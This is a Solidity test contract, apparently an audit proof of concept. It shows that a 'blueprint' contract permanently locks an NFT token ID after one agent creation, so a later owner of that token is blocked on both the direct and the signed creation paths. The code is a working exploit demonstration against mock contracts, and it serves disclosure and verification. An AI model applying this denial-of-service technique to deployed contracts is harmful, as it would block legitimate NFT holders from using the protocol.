// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L01_r1 is ExhibitHarness {
    MockERC721 nft;
    uint256 constant ALICE_PK = 0xA11CE1;
    uint256 constant BOB_PK = 0xB0B;
    address alice;
    address bob;

    function exploit() internal override {
        _impact("token_decimals", 18);
        alice = vm.addr(ALICE_PK);
        bob = vm.addr(BOB_PK);
        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(bob, 456);

        // Before probe: Bob creates agent with fresh NFT 456 (direct path)
        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            keccak256("projBefore"),
            "base64Proposal",
            address(0),
            "serverURL",
            456
        );
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        // Attack: Alice creates agent with NFT 123, then transfers NFT 123 to Bob
        vm.prank(alice);
        blueprint.createAgentWithNFT(
            keccak256("projAlice"), "base64Proposal", address(0), "serverURL", 123
        );
        nft.mint(bob, 123); // simulate transfer of NFT 123 to Bob

        // After probe: Bob tries direct createAgentWithNFT with tokenId 123 (must revert)
        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            keccak256("projAfter"),
            "base64Proposal",
            address(0),
            "serverURL",
            123
        );
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgentWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert (DoS)");

        // Parity check: signed path with Bob's signature (owns NFT, but tokenId locked)
        _assertSignedPathReverts(BOB_PK, 123, "bob signed path should revert");
        // Parity check: signed path with Alice's signature submitted by Bob (signer no longer owns NFT)
        _assertSignedPathReverts(ALICE_PK, 123, "alice signed path should revert");
    }

    function _assertSignedPathReverts(uint256 pk, uint256 tokenId, string memory err) private {
        bytes32 pid = keccak256(abi.encodePacked("projSig", pk, tokenId));
        string memory prop = "base64Proposal";
        string memory url = "serverURL";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(bob);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithSigWithNFT.selector,
                pid,
                prop,
                address(0),
                url,
                sig,
                tokenId
            )
        );
        assertFalse(ok, err);
    }
}
